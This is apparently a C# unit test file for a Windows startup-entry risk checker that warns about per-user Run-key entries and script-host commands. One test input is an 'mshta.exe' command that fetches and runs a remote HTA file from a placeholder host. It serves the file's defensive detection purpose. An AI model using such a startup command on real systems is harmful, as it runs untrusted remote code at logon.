using Otools.Net.StartAsAdmin.Core.Models;
using Otools.Net.StartAsAdmin.Core.Security;

namespace Otools.Net.StartAsAdmin.Core.Tests.Security;

public sealed class StartupEntryRiskTests
{
    [Fact]
    public void PerUserEntry_WarnsThatAnyProgramCouldHaveAddedIt()
    {
        var warning = StartupEntryRisk.Describe(Entry(StartupScope.CurrentUser, @"""C:\Program Files\App\app.exe"""));

        Assert.NotNull(warning);
        Assert.Contains(@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", warning, StringComparison.Ordinal);
    }

    [Fact]
    public void AllUsersEntryWithNormalProgram_HasNoWarnings() =>
        Assert.Empty(StartupEntryRisk.Warnings(Entry(StartupScope.AllUsers, @"""C:\Program Files\App\app.exe"" /min")));

    [Fact]
    public void ScriptHostEntry_IsFlaggedEvenForAllUsers()
    {
        var warning = Assert.Single(StartupEntryRisk.Warnings(Entry(StartupScope.AllUsers, @"C:\Windows\System32\cmd.exe /c C:\x\run.bat")));

        Assert.Contains("cmd.exe", warning, StringComparison.Ordinal);
    }

    [Fact]
    public void PerUserScriptHost_GetsBothWarnings() =>
        Assert.Equal(2, StartupEntryRisk.Warnings(Entry(StartupScope.CurrentUser, @"C:\Windows\System32\mshta.exe http://x.test/a.hta")).Count);

    private static StartupEntry Entry(StartupScope scope, string command) => new()
    {
        Id = "id",
        Name = "Helper",
        Command = command,
        Source = StartupSourceKind.Registry,
        Scope = scope,
        Location = @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
    };
}
